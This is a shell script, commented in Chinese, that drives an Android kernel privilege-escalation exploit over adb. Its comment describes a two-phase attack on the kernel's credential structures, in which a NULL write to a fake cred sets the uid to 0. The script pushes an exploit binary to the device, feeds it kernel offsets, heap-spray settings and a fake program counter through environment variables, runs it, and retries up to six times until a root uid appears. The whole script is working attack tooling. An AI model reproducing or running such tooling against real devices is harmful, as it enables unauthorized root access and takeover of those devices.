#!/bin/bash
# 两次 erase 版 cred 攻击：phase1 装 cred（child=fake_cred），phase2 NULL 写 fake_cred+4 ⇒ uid=0
ADB="adb -s 192.168.31.142:5555"; BIN=/tmp/glf.k9
ENVS='G12_TEXT_BASE=0xffffff8008080000 G12_STAMP_FX1=1 G12_FX1_TASKREL=0x7f8 G12_FX1_CHILD_OFF=0xc0 G12_FX1_LK_OFF=0x50 G12_SPRAY_LOOP=3 G12_TRIG_N=1 G12_FX2_UID=1 G12_FX_TWO_ERASE=1 G12_PARK_SPIN=1 G12_TASK_FROM_CUR=1 G12_R1ONLY=1 G12_R1_PC=0xdead0000000000cc G12_R1_RIGHT=0 G12_SKIP_TRIGGER=1'
wait_up(){ for i in $(seq 1 40); do timeout 8 $ADB connect 192.168.31.142:5555 >/dev/null 2>&1; U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); [ -n "$U" ] && [ "$U" -gt 25 ] 2>/dev/null && return 0; sleep 6; done; return 1; }
for a in 1 2 3 4 5 6; do
  wait_up || { echo "[$a] no device"; break; }
  timeout 90 $ADB push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
  echo "[$a] md5=$(timeout 20 $ADB shell 'md5sum /data/local/tmp/glfZ'|cut -d' ' -f1|tr -d '\r')"
  timeout 150 $ADB shell "cd /data/local/tmp && rm -f gl12.log fx2_uid.txt /sdcard/gl_w.txt; $ENVS timeout 40 ./glfZ root >/dev/null 2>&1; echo rc=\$?" 2>&1|tail -1
  sleep 5
  R=$(timeout 20 $ADB shell 'cat /data/local/tmp/fx2_uid.txt 2>/dev/null'|tr -d '\r')
  W=$(timeout 20 $ADB shell 'cat /sdcard/gl_w.txt 2>/dev/null'|tr -d '\r')
  echo "[$a] uidfile='$R'  wlog='$W'  up=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')"
  case "$R" in *"Uid:"*) echo "[$a] *** GOT UID ***"; break;; esac
done
